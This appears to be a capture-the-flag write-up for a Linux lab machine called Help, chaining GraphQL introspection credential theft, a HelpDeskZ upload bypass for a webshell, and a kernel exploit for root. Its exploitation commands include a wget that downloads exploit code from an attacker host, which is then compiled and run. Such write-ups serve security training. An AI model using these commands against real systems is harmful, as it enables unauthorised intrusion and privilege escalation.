# Help

> **OS:** Linux
> **Difficulty:** [unverified]
> **Status:** Rooted

## TL;DR

GraphQL introspection leaked credentials, a HelpDeskZ file-upload bypass (CVE-2017-11747) gave a webshell, and an outdated kernel (CVE-2017-16995) finished the chain to root.

## Recon

Nmap exposed SSH, HTTP, and port 3000 running Node.js.

## Foothold

### GraphQL on port 3000

Port 3000 was identified as GraphQL: the responses used `query` rather than `request/response`, and hitting `/graphql` returned a GraphQL-style error.

**Confirm GraphQL:**

```bash
curl -X POST http://10.10.10.121:3000/graphql \
  -H "Content-Type: application/json" \
  -d '{"query": "{__typename}"}'
```

**Pull the schema (introspection enabled):**

```bash
curl -X POST http://10.10.10.121:3000/graphql \
  -H "Content-Type: application/json" \
  -d '{"query": "{__schema{types{name,fields{name}}}}"}'
```

**Read credentials directly from the user type:**

```bash
curl -X POST http://10.10.10.121:3000/graphql \
  -H "Content-Type: application/json" \
  -d '{"query": "{user{username,password}}"}'
```

The MD5 hash returned cracked instantly via CrackStation.

### HelpDeskZ exploitation

Logged in with the credentials. The `/support` directory ran HelpDeskZ, which is vulnerable to **CVE-2017-11747**: files are written to disk *even when the UI shows "file not allowed"*.

Located the uploaded shell using the published exploit:

```bash
searchsploit -m 40300.py
python2 40300.py http://help.htb/support/uploads/tickets/ shell.php
```

Got a shell as the `help` user.

## Privilege Escalation

`uname -a` showed the kernel was old enough to be vulnerable to the eBPF privesc, **CVE-2017-16995**:

```bash
cd /tmp
wget http://10.10.16.16:8000/45010.c
gcc 45010.c -o exploit
chmod +x exploit
./exploit
```

Root.

## Summary

### Attack chain

1. **GraphQL introspection** → extracted credentials.
2. **HelpDeskZ file-upload bypass** → uploaded PHP shell.
3. **Reverse shell** as the `help` user.
4. **Kernel exploit (CVE-2017-16995)** → root.

### Key vulnerabilities

- Unauthenticated GraphQL with introspection enabled.
- HelpDeskZ 1.0.2 file-upload bypass (CVE-2017-11747).
- Outdated kernel vulnerable to the eBPF privesc.

## Lessons learned

- Always test GraphQL for introspection (`__schema`, `__typename`) — it's the schema-leak equivalent of `WSDL` for SOAP.
- Keep systems patched; old kernel exploits remain very reliable when available.
- API endpoints should require authentication and disable introspection in production.
